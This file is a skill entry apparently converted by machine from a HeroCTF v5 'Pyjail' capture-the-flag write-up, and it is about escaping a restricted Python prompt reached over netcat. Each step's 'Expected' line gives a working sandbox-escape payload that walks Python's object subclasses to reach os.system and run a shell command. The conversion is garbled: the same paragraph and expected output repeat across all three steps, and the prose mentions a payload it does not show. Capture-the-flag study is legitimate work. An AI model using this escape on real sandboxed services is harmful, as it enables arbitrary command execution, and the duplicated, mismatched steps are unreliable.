---
id: challenge-pyjail-e72ed6
name: Pyjail
description: 174 solves / 50 points Difficulty: Easy Overall difficulty for me (From 1-10 stars): ★☆☆☆☆☆☆☆☆☆
category: misc
triggers: [pyjail, general, heroctf v 5]
tools: [netcat, python]
artifacts: []
requires: [target]
auto: false
trusted: false
priority: 30
network: true
validation: imported
source_playbook: siunam321-ctf-writeups-eb661d12713b
source_type: challenge
version: 1.0.0
level: technique
depends_on: [misc-category-overview]
references: [skill:misc-category-overview]
created_at: 2026-12-20
updated_at: 2026-12-20
evaluation_status: unverified
---
# Pyjail

> Converted from a challenge write-up. **Reference only:** this is
> challenge-specific evidence, not a reusable technique. Keep
> `auto: false` and `trusted: false` unless a generic technique is
> extracted and separately tested.

**Source:** `siunam321-ctf-writeups-eb661d12713b.json` (`TECH-E063516DB9DDF694`)
**Source validation:** `imported`

## When to use

- Pyjail
- general
- HeroCTF V 5

## Steps

### 1. Find the flag

In this challenge, we can nc to the instance machine: In here, we can enter some python code: However, some characters are not allow: But we don't know it's a syntax error or a forbidden character... After fumbling around, I found this writeup from CSAW CTF Qualification Round 2020: Payload: What this payload does is using the string '' object to find the os module, and execute OS command via os.system(). Note: You can read more about that in my recent writeup in PwnMe Qualifications : “8 bits”'

```bash
┌[siunam♥earth]-(~/ctf/HeroCTF-v5/Misc/PyJail)-[2023.05.13|18:17:56(HKT)]
└> nc dyn-03.heroctf.fr 10441
>> hello
An error occured. But which...
>>
```

**Expected:** >> print(''.__class__.__mro__[1].__subclasses__()[109].__init__.__globals__['sys'].modules['os'].__dict__['system']('ls -lah')) total 16K drwxr-xr-x 1 root root 4.0K May 12 10:35 . drwxr-xr-x 1 root root 4.0K May 13 10:17 .. -rwsr-xr-x 1 root root 133 May 12 10:17 entry.sh -rwsr-xr-x 1 root root 845 May 12 10:17 pyjail.py 0

### 2. Find the flag (command 2)

In this challenge, we can nc to the instance machine: In here, we can enter some python code: However, some characters are not allow: But we don't know it's a syntax error or a forbidden character... After fumbling around, I found this writeup from CSAW CTF Qualification Round 2020: Payload: What this payload does is using the string '' object to find the os module, and execute OS command via os.system(). Note: You can read more about that in my recent writeup in PwnMe Qualifications : “8 bits”'

```bash
>> print(1+1)
2
```

**Expected:** >> print(''.__class__.__mro__[1].__subclasses__()[109].__init__.__globals__['sys'].modules['os'].__dict__['system']('ls -lah')) total 16K drwxr-xr-x 1 root root 4.0K May 12 10:35 . drwxr-xr-x 1 root root 4.0K May 13 10:17 .. -rwsr-xr-x 1 root root 133 May 12 10:17 entry.sh -rwsr-xr-x 1 root root 845 May 12 10:17 pyjail.py 0

### 3. Find the flag (command 3)

In this challenge, we can nc to the instance machine: In here, we can enter some python code: However, some characters are not allow: But we don't know it's a syntax error or a forbidden character... After fumbling around, I found this writeup from CSAW CTF Qualification Round 2020: Payload: What this payload does is using the string '' object to find the os module, and execute OS command via os.system(). Note: You can read more about that in my recent writeup in PwnMe Qualifications : “8 bits”'

```bash
>> _
An error occured. But which...
>> a
An error occured. But which...
```

**Expected:** >> print(''.__class__.__mro__[1].__subclasses__()[109].__init__.__globals__['sys'].modules['os'].__dict__['system']('ls -lah')) total 16K drwxr-xr-x 1 root root 4.0K May 12 10:35 . drwxr-xr-x 1 root root 4.0K May 13 10:17 .. -rwsr-xr-x 1 root root 133 May 12 10:17 entry.sh -rwsr-xr-x 1 root root 845 May 12 10:17 pyjail.py 0

## Placeholders to review

`HKT`

## Review checklist

- Replace challenge-specific paths, hostnames, hashes, and constants.
- Confirm the command works on a synthetic fixture.
- Set `auto: true` and `trusted: true` only after a successful test.
- Do not store live flags or credentials in this skill.
